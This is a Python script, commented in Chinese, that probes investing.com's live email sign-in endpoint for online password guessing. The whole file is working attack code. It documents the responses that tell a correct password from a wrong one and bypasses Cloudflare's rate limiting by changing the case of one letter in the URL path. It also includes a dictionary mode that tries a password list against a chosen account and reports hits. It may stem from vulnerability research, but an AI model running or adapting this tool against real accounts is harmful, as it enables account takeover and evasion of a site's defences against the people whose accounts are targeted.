#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
investing.com 登录口在线口令猜测可行性探针
端点: POST https://www.investing.com/members-admin/auth/signInByEmail
判据:
  错误口令      -> HTTP 200  {"response":"Invalid_Email_Pwd"}                       (~76B)
  正确口令      -> HTTP 200  {"response":"Not_Verified_Email","is_incomplete_status":true,...} (~2739B)
  CF 边缘限流   -> HTTP 429  {"error_code":1015,"title":"Error 1015: You are being rate limited"}
  绕过方式      -> 路径任意字母改大写 /members-admin/auth/SignInByEmail

用法:
  python signin_brute_probe.py --email probe<rand>@example.com --password '<PWD>' --burn 40
  python signin_brute_probe.py --email target@example.com --dict passwords.txt --rate 0.15
"""
import argparse
import json
import sys
import time

import requests

HOST = "https://www.investing.com"
P_LOWER = "/members-admin/auth/signInByEmail"
P_UPPER = "/members-admin/auth/SignInByEmail"   # 仅 S 大写：绕过 CF 1015 精确路径限流

HEADERS = {
    "X-Requested-With": "XMLHttpRequest",
    "Origin": "https://www.investing.com",
    "Referer": "https://www.investing.com/login",
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"),
}

ACCEPTED = {"Not_Verified_Email", "Success", "OK", "Verified"}


def payload(email, pwd):
    return {
        "email": email,
        "password": pwd,
        "logintoken": "12345",
        "includeTranslations": "true",
        "onAuthCompleteAction": '{"type":"topBar"}',
    }


def post(sess, path, email, pwd, timeout=20):
    return sess.post(HOST + path, headers=HEADERS,
                     data=payload(email, pwd), timeout=timeout)


def verdict(r):
    """返回 (verdict, detail)。只认 response 字段与 body 长度，不认 HTTP 状态码。"""
    txt = r.text or ""
    if r.status_code == 429 and ("1015" in txt or "rate limited" in txt.lower()):
        return "RATE_LIMITED", "%dB" % len(r.content)
    try:
        j = r.json()
    except Exception:
        return "UNKNOWN", "HTTP%d %dB 非JSON(可能被 CF 挑战页替换: 检查 UA/Origin)" % (
            r.status_code, len(r.content))
    resp = str(j.get("response", ""))
    if resp == "Invalid_Email_Pwd":
        return "BAD_PASSWORD", "%dB" % len(r.content)
    if resp in ACCEPTED or j.get("is_incomplete_status"):
        return "PASSWORD_ACCEPTED", "response=%s %dB" % (resp, len(r.content))
    return "UNKNOWN", "response=%s %dB" % (resp, len(r.content))


def one(sess, path, email, pwd, tag=""):
    t0 = time.time()
    r = post(sess, path, email, pwd)
    v, d = verdict(r)
    print("[%s] %-18s HTTP %d  %.3fs  %s  %s" % (
        tag, v, r.status_code, time.time() - t0, d, path))
    return v, d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--email", required=True)
    ap.add_argument("--password", default=None, help="用于最后一步的已知正确口令")
    ap.add_argument("--dict", default=None, help="口令字典文件，每行一个")
    ap.add_argument("--burn", type=int, default=40, help="无锁定压力测试次数")
    ap.add_argument("--rate", type=float, default=0.15, help="每次请求间隔秒")
    ap.add_argument("--out", default="signin_brute_probe.json")
    args = ap.parse_args()

    sess = requests.Session()
    log = []

    # 1) 失败基线
    v, d = one(sess, P_LOWER, args.email, "Bad0_password!", "baseline")
    log.append({"step": "baseline", "verdict": v, "detail": d})
    if v != "BAD_PASSWORD":
        print("!! 基线不是 BAD_PASSWORD：确认 email 为已注册账号、请求头/路径正确", file=sys.stderr)

    # 2)+3) 压力测试：小写观察 CF 1015，大写观察是否真正无频控
    stats = {"lower": {}, "upper": {}}
    for i in range(args.burn):
        if i % 2 == 0:
            path, key = P_LOWER, "lower"
        else:
            path, key = P_UPPER, "upper"
        v, d = one(sess, path, args.email, "Bad0_password!", "burn%d" % (i + 1))
        stats[key][v] = stats[key].get(v, 0) + 1
        log.append({"step": "burn", "i": i + 1, "path": path, "verdict": v})
        time.sleep(args.rate)
    print("小写统计:", stats["lower"])
    print("大写统计:", stats["upper"])

    # 4) 正确口令判定（必须在大写变体上打，避免被 1015 干扰）
    if args.password:
        v, d = one(sess, P_UPPER, args.email, args.password, "correct-pwd")
        log.append({"step": "correct-pwd", "verdict": v, "detail": d})
        print("判据: PASSWORD_ACCEPTED => 口令正确（Not_Verified_Email 亦为正确，仅邮箱未验证）")

    # 5) 可选：字典撞库模式
    if args.dict:
        hits = []
        with open(args.dict, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                pwd = line.rstrip("\r\n")
                if not pwd:
                    continue
                v, d = one(sess, P_UPPER, args.email, pwd, "dict")
                if v == "PASSWORD_ACCEPTED":
                    hits.append(pwd)
                    print(">>> HIT: %s" % pwd)
                    break
                time.sleep(args.rate)
        log.append({"step": "dict", "hits": hits})

    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(log, f, ensure_ascii=False, indent=2)
    print("证据已落盘: %s" % args.out)


if __name__ == "__main__":
    main()